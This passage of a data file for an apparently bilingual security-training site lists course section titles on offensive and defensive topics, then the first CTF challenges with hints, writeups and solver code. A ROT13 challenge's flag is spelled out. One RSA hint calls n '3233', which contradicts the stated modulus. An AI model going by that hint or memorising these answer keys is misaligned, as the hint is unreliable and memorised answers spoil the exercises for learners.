          {
            "id": "web-08-02",
            "title": "Jinja2 / Python 沙箱逃逸核心技术",
            "titleEn": "Jinja2 & Python Sandbox Escape Mechanics",
            "type": "article",
            "contentKey": "web-08-02"
          },
          {
            "id": "web-08-03",
            "title": "SSTI 绕过技巧与模板注入终极防御",
            "titleEn": "SSTI Bypasses & Ultimate Template Hardening",
            "type": "article",
            "contentKey": "web-08-03"
          }
        ]
      },
      {
        "id": "web-09",
        "title": "认证与会话安全系统攻防",
        "titleEn": "Authentication & Session Security",
        "difficulty": 2,
        "sections": [
          {
            "id": "web-09-01",
            "title": "JWT 原理与攻防：alg=none 与弱秘钥破解",
            "titleEn": "JWT Fundamentals: alg=none & Secret Cracking",
            "type": "article",
            "contentKey": "web-09-01"
          },
          {
            "id": "web-09-02",
            "title": "OAuth 2.0：授权码、重定向与 PKCE",
            "titleEn": "OAuth 2.0: authorization codes, redirects and PKCE",
            "type": "article",
            "contentKey": "web-09-02",
            "quizVersion": 2
          },
          {
            "id": "web-09-03",
            "title": "Session 固化、会话劫持与认证防御最佳实践",
            "titleEn": "Session Fixation, Hijacking & Modern Defense",
            "type": "article",
            "contentKey": "web-09-03"
          }
        ]
      },
      {
        "id": "web-10",
        "title": "高级 Web 攻击技术",
        "titleEn": "Advanced Web Attacks",
        "difficulty": 3,
        "sections": [
          {
            "id": "web-10-01",
            "title": "CORS 跨域资源共享错误配置与数据盗取",
            "titleEn": "CORS Misconfigurations & Data Exfiltration",
            "type": "article",
            "contentKey": "web-10-01"
          },
          {
            "id": "web-10-02",
            "title": "HTTP 请求走私：CL.TE 与 TE.CL 原理深度剖析",
            "titleEn": "HTTP Request Smuggling: CL.TE & TE.CL Mechanics",
            "type": "article",
            "contentKey": "web-10-02"
          },
          {
            "id": "web-10-03",
            "title": "WebSocket 安全风险与现代 Web 攻防演进",
            "titleEn": "WebSocket Security & Advanced Web Attack Defense",
            "type": "article",
            "contentKey": "web-10-03"
          }
        ]
      }
    ]
  },
  {
    "id": "pentest",
    "title": "渗透测试",
    "titleEn": "Penetration Testing",
    "icon": "🎯",
    "color": "#00ff88",
    "desc": "信息收集、漏洞利用、权限提升方法论",
    "descEn": "Information gathering, exploitation, privilege escalation methodology",
    "chapters": [
      {
        "id": "pentest-01",
        "title": "信息收集与资产侦察",
        "titleEn": "Reconnaissance & Asset Discovery",
        "difficulty": 2,
        "sections": [
          {
            "id": "pentest-01-01",
            "title": "被动侦察与开源情报 (OSINT)",
            "titleEn": "OSINT & Passive Reconnaissance",
            "type": "article",
            "contentKey": "pentest-01-01"
          },
          {
            "id": "pentest-01-02",
            "title": "Nmap 端口状态：用本机服务做对照",
            "titleEn": "Nmap port states: compare with a local service",
            "type": "article",
            "contentKey": "pentest-01-02",
            "quizVersion": 2
          },
          {
            "id": "pentest-01-03",
            "title": "Web 资产发现与目录/子域名爆破",
            "titleEn": "Subdomain & Directory Fuzzing",
            "type": "article",
            "contentKey": "pentest-01-03"
          }
        ]
      },
      {
        "id": "pentest-02",
        "title": "漏洞利用与权限提升",
        "titleEn": "Exploitation & Privilege Escalation",
        "difficulty": 3,
        "sections": [
          {
            "id": "pentest-02-01",
            "title": "漏洞利用基础与 Reverse Shell 反弹大全",
            "titleEn": "Exploit Fundamentals & Reverse Shells",
            "type": "article",
            "contentKey": "pentest-02-01"
          },
          {
            "id": "pentest-02-02",
            "title": "Linux 权限提升核心手艺：SUID 与 Sudo 误配置",
            "titleEn": "Linux Privilege Escalation: SUID & Sudo Flaws",
            "type": "article",
            "contentKey": "pentest-02-02"
          },
          {
            "id": "pentest-02-03",
            "title": "Windows 权限提升核心手艺：特权令牌与错误配置",
            "titleEn": "Windows Privilege Escalation: Tokens & Misconfigurations",
            "type": "article",
            "contentKey": "pentest-02-03"
          }
        ]
      },
      {
        "id": "pentest-03",
        "title": "Metasploit 框架实战",
        "titleEn": "Metasploit Framework",
        "difficulty": 3,
        "sections": [
          {
            "id": "pentest-03-01",
            "title": "Metasploit 架构大白话与 msfconsole 核心操作",
            "titleEn": "MSF Architecture & Basic Operations",
            "type": "article",
            "contentKey": "pentest-03-01"
          },
          {
            "id": "pentest-03-02",
            "title": "msfvenom 载荷生成与多架构反弹",
            "titleEn": "msfvenom Payload Generation & Multi/Handler",
            "type": "article",
            "contentKey": "pentest-03-02"
          },
          {
            "id": "pentest-03-03",
            "title": "Meterpreter 会话深度控制与后渗透基础",
            "titleEn": "Meterpreter In-Depth Control",
            "type": "article",
            "contentKey": "pentest-03-03"
          }
        ]
      },
      {
        "id": "pentest-04",
        "title": "域渗透与 AD 攻击",
        "titleEn": "Active Directory Penetration",
        "difficulty": 4,
        "sections": [
          {
            "id": "pentest-04-01",
            "title": "Active Directory 域架构与 Kerberos 认证体系",
            "titleEn": "AD Architecture & Kerberos Protocol",
            "type": "article",
            "contentKey": "pentest-04-01"
          },
          {
            "id": "pentest-04-02",
            "title": "经典域内攻击：Pass-the-Hash 与 Kerberoasting 实战",
            "titleEn": "Pass-the-Hash & Kerberoasting",
            "type": "article",
            "contentKey": "pentest-04-02"
          },
          {
            "id": "pentest-04-03",
            "title": "BloodHound 域关系分析与 DCSync 终极利用",
            "titleEn": "BloodHound Graph & DCSync Attack",
            "type": "article",
            "contentKey": "pentest-04-03"
          }
        ]
      },
      {
        "id": "pentest-05",
        "title": "后渗透与横向移动",
        "titleEn": "Post-Exploitation & Lateral Movement",
        "difficulty": 3,
        "sections": [
          {
            "id": "pentest-05-01",
            "title": "内网穿透与多级代理搭建",
            "titleEn": "Pivoting & SOCKS Proxies",
            "type": "article",
            "contentKey": "pentest-05-01"
          },
          {
            "id": "pentest-05-02",
            "title": "内网横向移动三大神器：PsExec、WMI 与 WinRM",
            "titleEn": "Lateral Movement Tooling: PsExec, WMI & WinRM",
            "type": "article",
            "contentKey": "pentest-05-02"
          },
          {
            "id": "pentest-05-03",
            "title": "权限维持与痕迹清理核心防线",
            "titleEn": "Persistence & Anti-Forensics",
            "type": "article",
            "contentKey": "pentest-05-03"
          }
        ]
      }
    ]
  },
  {
    "id": "malware",
    "title": "恶意软件分析与逆向",
    "titleEn": "Malware Analysis & Reverse Engineering",
    "icon": "🦠",
    "color": "#ff5252",
    "desc": "从静态特征提取到动态沙箱监控、YARA特征工程与真实威胁逆向剖析",
    "descEn": "From static feature extraction to dynamic sandbox monitoring, YARA rule engineering & real-world threat dissections.",
    "chapters": [
      {
        "id": "malw-01",
        "title": "恶意软件分类学与感染载体",
        "titleEn": "Malware Taxonomy & Infection Vectors",
        "difficulty": 1,
        "sections": [
          {
            "id": "malw-01-01",
            "title": "恶意软件全景分类与演化图谱",
            "titleEn": "Malware Taxonomy: Viruses, Worms & Trojans",
            "contentKey": "malw-01-01"
          },
          {
            "id": "malw-01-02",
            "title": "初始访问与投递载体解剖",
            "titleEn": "Initial Access Vectors: Phishing, Macros & LOLBins",
            "contentKey": "malw-01-02"
          },
          {
            "id": "malw-01-03",
            "title": "恶意软件分析环境：先验证隔离",
            "titleEn": "Malware analysis environments: verify isolation first",
            "contentKey": "malw-01-03",
            "quizVersion": 2
          }
        ]
      },
      {
        "id": "malw-02",
        "title": "静态分析与二进制指纹工程",
        "titleEn": "Static Analysis & Binary Fingerprinting",
        "difficulty": 2,
        "sections": [
          {
            "id": "malw-02-01",
            "title": "Windows PE 格式深度解剖与 Imphash",
            "titleEn": "PE Anatomy, Headers & Imphash Fingerprinting",
            "contentKey": "malw-02-01"
          },
          {
            "id": "malw-02-02",
            "title": "字符串取证与混淆解密",
            "titleEn": "Strings, FLOSS & Deobfuscation Techniques",
            "contentKey": "malw-02-02"
          },
          {
            "id": "malw-02-03",
            "title": "加壳检测、熵值分析与 OEP 寻踪",
            "titleEn": "Packing, Entropy Analysis & Finding the OEP",
            "contentKey": "malw-02-03"
          }
        ]
      },
      {
        "id": "malw-03",
        "title": "动态行为监控与反分析对抗",
        "titleEn": "Dynamic Behavioral Monitoring & Anti-Analysis",
        "difficulty": 2,
        "sections": [
          {
            "id": "malw-03-01",
            "title": "动态沙箱插桩与系统监控",
            "titleEn": "Dynamic Instrumentation: Procmon & Regshot",
            "contentKey": "malw-03-01"
          },
          {
            "id": "malw-03-02",
            "title": "网络流量模拟与 C2 追踪",
            "titleEn": "Network Telemetry: FakeNet-NG & INetSim",
            "contentKey": "malw-03-02"
          },
          {
            "id": "malw-03-03",
            "title": "反分析、反调试与反沙箱对抗",
            "titleEn": "Anti-Analysis: Evasion & Timing Checks",
            "contentKey": "malw-03-03"
          }
        ]
      },
      {
        "id": "malw-04",
        "title": "YARA 威胁特征工程与规则编写",
        "titleEn": "Threat Signature Engineering & YARA Rules",
        "difficulty": 3,
        "sections": [
          {
            "id": "malw-04-01",
            "title": "YARA 规则基础语法与核心元数据规范",
            "titleEn": "YARA Foundations: Meta, Strings & Hex Wildcards",
            "contentKey": "malw-04-01"
          },
          {
            "id": "malw-04-02",
            "title": "高级匹配条件与 PE 模块深度结合",
            "titleEn": "Advanced Conditions: pe.imphash & Math Entropy",
            "contentKey": "malw-04-02"
          },
          {
            "id": "malw-04-03",
            "title": "真实威胁规则编写实战",
            "titleEn": "WannaCry & Cobalt Strike YARA Engineering",
            "contentKey": "malw-04-03"
          }
        ]
      },
      {
        "id": "malw-05",
        "title": "真实世界恶意软件与高级威胁复盘",
        "titleEn": "Real-World Malware & Advanced Threat Dissections",
        "difficulty": 3,
        "sections": [
          {
            "id": "malw-05-01",
            "title": "Stuxnet 震网工控病毒与物理破坏深度复盘",
            "titleEn": "Stuxnet Anatomy: LNK 0-day, PLC Interception",
            "contentKey": "malw-05-01"
          },
          {
            "id": "malw-05-02",
            "title": "勒索软件演化史与 WannaCry/LockBit 逆向剖析",
            "titleEn": "Ransomware Evolution: SMB EternalBlue, Hybrid Encryption",
            "contentKey": "malw-05-02"
          },
          {
            "id": "malw-05-03",
            "title": "模块化僵尸网络与供应链投毒",
            "titleEn": "Modular Botnets & Supply Chain Trojans",
            "contentKey": "malw-05-03"
          }
        ]
      }
    ]
  },
  {
    "id": "ctf-guide",
    "title": "CTF 实战攻防",
    "titleEn": "CTF Combat Strategy",
    "icon": "🚩",
    "color": "#e056fd",
    "desc": "CTF 赛事体系、战备武器库、PWN 栈溢出与 ROP 链、Reverse 逆向与反调试、Web 攻防进阶、Crypto 密码学实战破译、Misc 杂项取证与 AWD 自动化攻防",
    "descEn": "CTF competition architecture, arsenal setup, PWN stack overflow & ROP chains, Reverse engineering & anti-debugging, advanced Web exploitation, Crypto cryptanalysis, Misc forensics & AWD automated combat",
    "chapters": [
      {
        "id": "ctfg-01",
        "title": "CTF 赛事体系、战备与武器库",
        "titleEn": "CTF Architecture, Arsenal & Strategic Workflow",
        "difficulty": 1,
        "sections": [
          {
            "id": "ctfg-01-01",
            "title": "竞赛赛制与规则 (Jeopardy / AWD / 动态计分)",
            "titleEn": "Competition Modes: Jeopardy, AWD & Dynamic Scoring",
            "type": "article",
            "contentKey": "ctfg-01-01"
          },
          {
            "id": "ctfg-01-02",
            "title": "战备环境与武器库 (Docker / pwntools / CyberChef)",
            "titleEn": "Battle-Ready Toolchain & Weaponry Architecture",
            "type": "article",
            "contentKey": "ctfg-01-02"
          },
          {
            "id": "ctfg-01-03",
            "title": "解题思维与 Writeup 沉淀 (信息收集 / 漏洞猜想 / 攻击链还原)",
            "titleEn": "Problem Solving Pipeline & High-Value Writeups",
            "type": "article",
            "contentKey": "ctfg-01-03"
          }
        ]
      },
      {
        "id": "ctfg-02",
        "title": "PWN 二进制漏洞利用实战",
        "titleEn": "PWN: Binary Exploitation in Practice",
        "difficulty": 3,
        "sections": [
          {
            "id": "ctfg-02-01",
            "title": "栈内存安全：边界、字节序和诊断证据",
            "titleEn": "Stack memory safety: bounds, byte order, and diagnostic evidence",
            "type": "article",
            "contentKey": "ctfg-02-01",
            "quizVersion": 2
          },
          {
            "id": "ctfg-02-02",
            "title": "Ret2libc 与 ROP 链高级构造",
            "titleEn": "Ret2libc & Advanced ROP Chain Crafting",
            "type": "article",
            "contentKey": "ctfg-02-02"
          },
          {
            "id": "ctfg-02-03",
            "title": "格式化字符串与内存任意读写",
            "titleEn": "Format String Vulnerabilities & Arbitrary Memory R/W",
            "type": "article",
            "contentKey": "ctfg-02-03"
          }
        ]
      },
      {
        "id": "ctfg-03",
        "title": "Reverse 逆向工程与反反编译",
        "titleEn": "Reverse Engineering & Anti-Decompilation",
        "difficulty": 3,
        "sections": [
          {
            "id": "ctfg-03-01",
            "title": "静态反编译与逆向分析 (IDA Pro / Ghidra)",
            "titleEn": "Static Decompilation & Flow Analysis (IDA / Ghidra)",
            "type": "article",
            "contentKey": "ctfg-03-01"
          },
          {
            "id": "ctfg-03-02",
            "title": "动态调试与控制流追踪 (GDB-GEF / 断点技法)",
            "titleEn": "Dynamic Debugging & Flow Tracing (GDB-GEF / Breakpoints)",
            "type": "article",
            "contentKey": "ctfg-03-02"
          },
          {
            "id": "ctfg-03-03",
            "title": "魔改算法还原与反调试对抗",
            "titleEn": "Custom Cryptographic Algorithms & Anti-Debugging Bypass",
            "type": "article",
            "contentKey": "ctfg-03-03"
          }
        ]
      },
      {
        "id": "ctfg-04",
        "title": "Web 攻防对抗进阶",
        "titleEn": "Advanced Web Security & Exploit Chains",
        "difficulty": 2,
        "sections": [
          {
            "id": "ctfg-04-01",
            "title": "PHP 伪协议与文件包含深度利用",
            "titleEn": "PHP Wrappers & Advanced File Inclusion",
            "type": "article",
            "contentKey": "ctfg-04-01"
          },
          {
            "id": "ctfg-04-02",
            "title": "模板注入 (SSTI) 与 Python 沙箱逃逸",
            "titleEn": "Server-Side Template Injection (SSTI) & Sandbox Escapes",
            "type": "article",
            "contentKey": "ctfg-04-02"
          },
          {
            "id": "ctfg-04-03",
            "title": "原型链污染、条件竞争与二次注入",
            "titleEn": "Prototype pollution, race conditions and second-order injection",
            "type": "article",
            "contentKey": "ctfg-04-03"
          }
        ]
      },
      {
        "id": "ctfg-05",
        "title": "Crypto 密码学实战破译",
        "titleEn": "Crypto: Applied Cryptanalysis & Attacks",
        "difficulty": 3,
        "sections": [
          {
            "id": "ctfg-05-01",
            "title": "古典密码、编码混淆与频率分析",
            "titleEn": "Classical Ciphers, Encoding & Frequency Analysis",
            "type": "article",
            "contentKey": "ctfg-05-01"
          },
          {
            "id": "ctfg-05-02",
            "title": "RSA 数论攻击模型与 SageMath 破译",
            "titleEn": "RSA Mathematical Attacks & SageMath Automation",
            "type": "article",
            "contentKey": "ctfg-05-02"
          },
          {
            "id": "ctfg-05-03",
            "title": "分组密码模式缺陷与填充假脱 / 字节翻转",
            "titleEn": "Block Cipher Flaws, Padding Oracle & Bit-Flipping",
            "type": "article",
            "contentKey": "ctfg-05-03"
          }
        ]
      },
      {
        "id": "ctfg-06",
        "title": "Misc 杂项与数字取证",
        "titleEn": "Misc: Digital Forensics & Steganography",
        "difficulty": 2,
        "sections": [
          {
            "id": "ctfg-06-01",
            "title": "多媒体隐写与文件魔数结构解析",
            "titleEn": "Multimedia Steganography & File Magic Carving",
            "type": "article",
            "contentKey": "ctfg-06-01"
          },
          {
            "id": "ctfg-06-02",
            "title": "流量包取证与硬件 HID 协议重构",
            "titleEn": "Traffic Capture Forensics & USB HID Protocol Carving",
            "type": "article",
            "contentKey": "ctfg-06-02"
          },
          {
            "id": "ctfg-06-03",
            "title": "压缩包取证：ZIP 标志位、CRC32 与已知明文",
            "titleEn": "Archive forensics: ZIP flags, CRC32 and known plaintext",
            "type": "article",
            "contentKey": "ctfg-06-03"
          }
        ]
      },
      {
        "id": "ctfg-07",
        "title": "AWD 攻防对抗体系",
        "titleEn": "AWD: Attack With Defense Strategy",
        "difficulty": 3,
        "sections": [
          {
            "id": "ctfg-07-01",
            "title": "AWD 赛制规则与黄金防御 15 分钟",
            "titleEn": "AWD Rules & Golden 15-Minute Defensive SOP",
            "type": "article",
            "contentKey": "ctfg-07-01"
          },
          {
            "id": "ctfg-07-02",
            "title": "全流量监控、暗桩捕获与应急修补",
            "titleEn": "Full Traffic Monitoring, Trap Sniffing & Quick Patching",
            "type": "article",
            "contentKey": "ctfg-07-02"
          },
          {
            "id": "ctfg-07-03",
            "title": "自动化攻击农场与批量 Flag 提交",
            "titleEn": "Automated Attack Farm & High-Speed Flag Harvesting",
            "type": "article",
            "contentKey": "ctfg-07-03"
          }
        ]
      }
    ]
  },
  {
    "id": "cloudsec",
    "title": "云原生与容器安全",
    "titleEn": "Cloud & Container Security",
    "icon": "☁",
    "color": "#00e5ff",
    "desc": "从 Linux 命名空间隔离到容器逃逸、镜像加固、K8s RBAC 与云元数据攻防",
    "descEn": "From Linux namespace isolation to container escapes, image hardening, K8s RBAC & cloud metadata security.",
    "chapters": [
      {
        "id": "cloud-01",
        "title": "容器核心底层机制与隔离安全",
        "titleEn": "Container Internals & Isolation Architecture",
        "difficulty": 2,
        "sections": [
          {
            "id": "cloud-01-01",
            "title": "Linux 命名空间与 PID/Net/Mnt 隔离机制",
            "titleEn": "Linux Namespaces & Process Isolation",
            "contentKey": "cloud-01-01"
          },
          {
            "id": "cloud-01-02",
            "title": "控制组 (Cgroups v1/v2) 资源配额与 DoS 防护",
            "titleEn": "Cgroups Resource Constraints & DoS Defense",
            "contentKey": "cloud-01-02"
          },
          {
            "id": "cloud-01-03",
            "title": "运行时特权缩减：Capabilities 权能划分与 Seccomp 过滤",
            "titleEn": "Linux Capabilities & Seccomp System Call Filtering",
            "contentKey": "cloud-01-03"
          }
        ]
      },
      {
        "id": "cloud-02",
        "title": "容器逃逸攻防与特权滥用",
        "titleEn": "Container Breakouts & Privilege Abuse",
        "difficulty": 3,
        "sections": [
          {
            "id": "cloud-02-01",
            "title": "特权容器与敏感宿主机挂载逃逸",
            "titleEn": "Privileged Containers & Sensitive Host Mount Breakout",
            "contentKey": "cloud-02-01"
          },
          {
            "id": "cloud-02-02",
            "title": "内核机制利用与 cgroup release_agent 逃逸实战",
            "titleEn": "Kernel Exploits & cgroup release_agent Breakout",
            "contentKey": "cloud-02-02"
          },
          {
            "id": "cloud-02-03",
            "title": "Docker Socket 挂载滥用与容器逃逸",
            "titleEn": "Docker Socket Mount Abuse & Daemon Breakout",
            "contentKey": "cloud-02-03"
          }
        ]
      },
      {
        "id": "cloud-03",
        "title": "容器镜像安全与软件供应链",
        "titleEn": "Container Image & Supply Chain Security",
        "difficulty": 3,
        "sections": [
          {
            "id": "cloud-03-01",
            "title": "镜像分层结构与敏感数据残留恢复",
            "titleEn": "OverlayFS Layering & Sensitive Secret Recovery",
            "contentKey": "cloud-03-01"
          },
          {
            "id": "cloud-03-02",
            "title": "Dockerfile 安全加固基线与多阶段构建",
            "titleEn": "Dockerfile Hardening Baselines & Multi-Stage Builds",
            "contentKey": "cloud-03-02"
          },
          {
            "id": "cloud-03-03",
            "title": "镜像签名、漏洞扫描与 SBOM 供应链实践",
            "titleEn": "Image Scanning, Cosign Signatures & SBOM",
            "contentKey": "cloud-03-03"
          }
        ]
      },
      {
        "id": "cloud-04",
        "title": "Kubernetes 集群架构与核心攻防",
        "titleEn": "Kubernetes Architecture & Cluster Security",
        "difficulty": 3,
        "sections": [
          {
            "id": "cloud-04-01",
            "title": "K8s API Server 未授权访问与 Kubelet 端口攻防",
            "titleEn": "K8s API Server Misconfigs & Kubelet 10250 Exploitation",
            "contentKey": "cloud-04-01"
          },
          {
            "id": "cloud-04-02",
            "title": "RBAC 角色权限模型与 ServiceAccount 凭据滥用",
            "titleEn": "RBAC Role Models & ServiceAccount Token Abuse",
            "contentKey": "cloud-04-02",
            "quizVersion": 2
          },
          {
            "id": "cloud-04-03",
            "title": "集群网络策略与 CNI 跨节点隔离",
            "titleEn": "Kubernetes NetworkPolicy & CNI Microsegmentation",
            "contentKey": "cloud-04-03"
          }
        ]
      },
      {
        "id": "cloud-05",
        "title": "公有云元数据与运行时威胁感知",
        "titleEn": "Cloud Metadata SSRF & Runtime Threat Detection",
        "difficulty": 3,
        "sections": [
          {
            "id": "cloud-05-01",
            "title": "EC2 实例元数据：IMDSv2 与临时凭据边界",
            "titleEn": "EC2 instance metadata: IMDSv2 and temporary-credential boundaries",
            "contentKey": "cloud-05-01",
            "quizVersion": 2
          },
          {
            "id": "cloud-05-02",
            "title": "Falco 规则编写与 eBPF 内核级抓现行",
            "titleEn": "Runtime Defense: Falco Rules & eBPF Threat Telemetry",
            "contentKey": "cloud-05-02"
          },
          {
            "id": "cloud-05-03",
            "title": "云安全态势管理 (CSPM) 与自动化合规审计",
            "titleEn": "Cloud Security Posture Management & Compliance Baselines",
            "contentKey": "cloud-05-03"
          }
        ]
      }
    ]
  },
  {
    "id": "dfir",
    "title": "蓝队监控与应急取证",
    "titleEn": "Blue Team & Digital Forensics",
    "icon": "🛡",
    "color": "#4d96ff",
    "desc": "企业 SOC 日志分析、IR 黄金四小时处置、Windows/Linux 痕迹取证、Volatility 内存逆向与网络流量溯源",
    "descEn": "Enterprise SOC operations, 4-hour IR containment, Windows/Linux host artifacts, Volatility memory analysis, and network traffic attribution",
    "chapters": [
      {
        "id": "dfir-01",
        "title": "安全运营中心 (SOC) 与威胁遥测",
        "titleEn": "SOC Telemetry & Threat Hunting",
        "difficulty": 3,
        "sections": [
          {
            "id": "dfir-01-01",
            "title": "企业 SOC 架构、SIEM 平台与 Syslog 日志流水线",
            "titleEn": "Enterprise SOC Architecture, SIEM Platforms & Syslog Pipelines",
            "type": "article",
            "contentKey": "dfir-01-01"
          },
          {
            "id": "dfir-01-02",
            "title": "Windows 安全事件日志深度研读 (4624, 4672 & 7045)",
            "titleEn": "Windows Security Event Log Analysis (4624, 4672 & 7045)",
            "type": "article",
            "contentKey": "dfir-01-02"
          },
          {
            "id": "dfir-01-03",
            "title": "终端威胁遥测：Sysmon 部署与高危行为探针配置",
            "titleEn": "Endpoint Threat Telemetry: Sysmon Deployment & High-Fidelity Configs",
            "type": "article",
            "contentKey": "dfir-01-03"
          }
        ]
      },
      {
        "id": "dfir-02",
        "title": "应急响应规范与勒索排查 (IR SOP)",
        "titleEn": "Incident Response SOP & Ransomware Containment",
        "difficulty": 3,
        "sections": [
          {
            "id": "dfir-02-01",
            "title": "应急响应：NIST CSF 2.0 与首次处置",
            "titleEn": "Incident response: NIST CSF 2.0 and initial triage",
            "type": "article",
            "contentKey": "dfir-02-01",
            "quizVersion": 2
          },
          {
            "id": "dfir-02-02",
            "title": "勒索事件：隔离、保全与恢复验证",
            "titleEn": "Ransomware response: contain, preserve and verify recovery",
            "type": "article",
            "contentKey": "dfir-02-02",
            "quizVersion": 2
          },
          {
            "id": "dfir-02-03",
            "title": "Linux 应急排查：从 SSH 日志还原时间线",
            "titleEn": "Linux triage: reconstruct an SSH timeline",
            "type": "article",
            "contentKey": "dfir-02-03",
            "quizVersion": 2,
            "hasTask": true
          }
        ]
      },
      {
        "id": "dfir-03",
        "title": "Windows 操作系统痕迹与持久化取证",
        "titleEn": "Windows Host Artifacts & Persistence Forensics",
        "difficulty": 4,
        "sections": [
          {
            "id": "dfir-03-01",
            "title": "程序执行痕迹：Prefetch、Shimcache 与 Amcache",
            "titleEn": "Execution artifacts: Prefetch, Shimcache and Amcache",
            "type": "article",
            "contentKey": "dfir-03-01",
            "quizVersion": 2
          },
          {
            "id": "dfir-03-02",
            "title": "持久化驻留排查：计划任务、注册表 Run 键与 WMI 事件订阅",
            "titleEn": "Persistence Hunting: Scheduled Tasks, Run Keys & WMI Event Subscriptions",
            "type": "article",
            "contentKey": "dfir-03-02"
          },
          {
            "id": "dfir-03-03",
            "title": "文件操作与外设痕迹：Shellbags, Jump Lists, USB 插入与回收站取证",
            "titleEn": "File & USB Forensics: Shellbags, Jump Lists, USB History & Recycle Bin",
            "type": "article",
            "contentKey": "dfir-03-03"
          }
        ]
      },
      {
        "id": "dfir-04",
        "title": "内存取证与进程注入深度逆向",
        "titleEn": "Memory Forensics & Process Injection Analysis",
        "difficulty": 4,
        "sections": [
          {
            "id": "dfir-04-01",
            "title": "易失性内存抓取规范与司法存证证据链 (FTK Imager & DumpIt)",
            "titleEn": "Volatile Memory Acquisition & Forensic Chain of Custody (FTK & DumpIt)",
            "type": "article",
            "contentKey": "dfir-04-01"
          },
          {
            "id": "dfir-04-02",
            "title": "Volatility 3：交叉验证进程与内存注入线索",
            "titleEn": "Volatility 3: corroborate process and memory injection findings",
            "type": "article",
            "contentKey": "dfir-04-02",
            "quizVersion": 2
          },
          {
            "id": "dfir-04-03",
            "title": "内存注入、反射 DLL 提取与无文件落地攻击还原",
            "titleEn": "Process Injection, Reflective DLL Extraction & Fileless Malware Reconstruction",
            "type": "article",
            "contentKey": "dfir-04-03"
          }
        ]
      },
      {
        "id": "dfir-05",
        "title": "网络流量调查与威胁情报画像",
        "titleEn": "Network Traffic Forensics & Threat Intelligence",
        "difficulty": 4,
        "sections": [
          {
            "id": "dfir-05-01",
            "title": "Wireshark & Tshark 流量取证：还原攻击载荷与凭据抓取",
            "titleEn": "Wireshark & Tshark Forensics: Payload Reconstruction & Credential Carving",
            "type": "article",
            "contentKey": "dfir-05-01"
          },
          {
            "id": "dfir-05-02",
            "title": "隐蔽 C2 通信协议取证：DNS 隧道与 HTTP Beacon 频度建模",
            "titleEn": "Covert C2 Communications: DNS Tunneling & HTTP Beacon Jitter Modeling",
            "type": "article",
            "contentKey": "dfir-05-02"
          },
          {
            "id": "dfir-05-03",
            "title": "威胁情报 (CTI) 与 MITRE ATT&CK 溯源画像",
            "titleEn": "Cyber Threat Intelligence (CTI) & MITRE ATT&CK Attribution Profiling",
            "type": "article",
            "contentKey": "dfir-05-03"
          }
        ]
      }
    ]
  }
];

const CTF_CHALLENGES = [
  {
    "id": "ctf-002",
    "title": "ROT-What?",
    "titleEn": "ROT-What?",
    "category": "Crypto",
    "difficulty": 1,
    "points": 50,
    "tags": [
      "凯撒密码",
      "入门",
      "古典密码"
    ],
    "tagsEn": [
      "Caesar",
      "Beginner",
      "Classical"
    ],
    "desc": "Gur synt vf pnrfne_vf_abg_rapelcgvba. 这是什么？看起来像英文但完全不可读...",
    "descEn": "Gur synt vf pnrfne_vf_abg_rapelcgvba. What is this?",
    "hints": [
      "密文看起来像英文但每个字母都被替换了",
      "这是凯撒密码（移位密码），尝试不同的移位量（1-25）",
      "ROT13 是最常见的变体，每个字母向后移 13 位（A→N, B→O...）"
    ],
    "hintsEn": [
      "Ciphertext looks like shifted English",
      "Try Caesar cipher with different shifts (1-25)",
      "ROT13 shifts each letter by 13"
    ],
    "writeup": "Step 1: 观察密文 'Gur synt vf pnrfne_vf_abg_rapelcgvba'，看起来像被移位过的英文。\nStep 2: 使用 ROT13 解码（移位 13）：G→T, u→h, r→e... 得到 'The flag is caesar_is_not_encryption'。\nStep 3: 或者遍历所有 25 个移位量，找到可读的明文。\n\n关键代码:\ndef rot(c, k):\n    if 'a'<=c<='z': return chr((ord(c)-97+k)%26+97)\n    if 'A'<=c<='Z': return chr((ord(c)-65+k)%26+65)\n    return c\ndef rot_decode(s, k):\n    return ''.join(rot(c, k) for c in s)\nprint(rot_decode('Gur synt...', 13))",
    "writeupEn": "Apply ROT13: Gur→The, synt→flag → 'The flag is caesar_is_not_encryption'",
    "starterCode": "def rot_decode(ciphertext, shift):\n    \"\"\"用指定移位量解密凯撒密码\"\"\"\n    result = []\n    for c in ciphertext:\n        if 'a' <= c <= 'z':\n            result.append(chr((ord(c) - ord('a') - shift) % 26 + ord('a')))\n        elif 'A' <= c <= 'Z':\n            result.append(chr((ord(c) - ord('A') - shift) % 26 + ord('A')))\n        else:\n            result.append(c)\n    return ''.join(result)\n\ncipher = \"Gur synt vf pnrfne_vf_abg_rapelcgvba\"\n# 试试所有移位量\nfor shift in range(1, 26):\n    plain = rot_decode(cipher, shift)\n    if 'flag' in plain.lower():\n        print(f\"Shift {shift}: {plain}\")",
    "codeable": true,
    "simulated": false
  },
  {
    "id": "ctf-001",
    "title": "Baby RSA",
    "titleEn": "Baby RSA",
    "category": "Crypto",
    "difficulty": 2,
    "points": 100,
    "tags": [
      "RSA",
      "因数分解",
      "入门"
    ],
    "tagsEn": [
      "RSA",
      "Factorization",
      "Beginner"
    ],
    "desc": "小 n 的 RSA 实战。已知：n = 15297932317777965528678497944361558209137991，e = 65537，密文 c = 7899748134445953211938138392373749670740551。这个 n 的两个质因子里有一个非常小——用 sympy.factorint() 或 factordb.com 几毫秒就能分解它。拿到 p、q 后按标准流程解密即可。",
    "descEn": "Real RSA challenge. n = 15297932317777965528678497944361558209137991, e = 65537, c = 7899748134445953211938138392373749670740551. One of the two prime factors of n is tiny — sympy.factorint() or factordb.com cracks it in milliseconds. Recover p, q and decrypt.",
    "hints": [
      "n 只有 3233，直接分解就能得到 p 和 q",
      "使用 sympy.factorint(n) 或 factordb.com 在线分解 n 得到 p 和 q",
      "φ(n)=(p-1)(q-1), d=pow(e,-1,φ(n)), m=pow(c,d,n), 用 long_to_bytes 转换"
    ],
    "hintsEn": [
      "n is only 3233, factor it directly",
      "Use sympy.factorint(n) or factordb.com",
      "Compute phi, d, m=pow(c,d,n), convert with long_to_bytes"
    ],
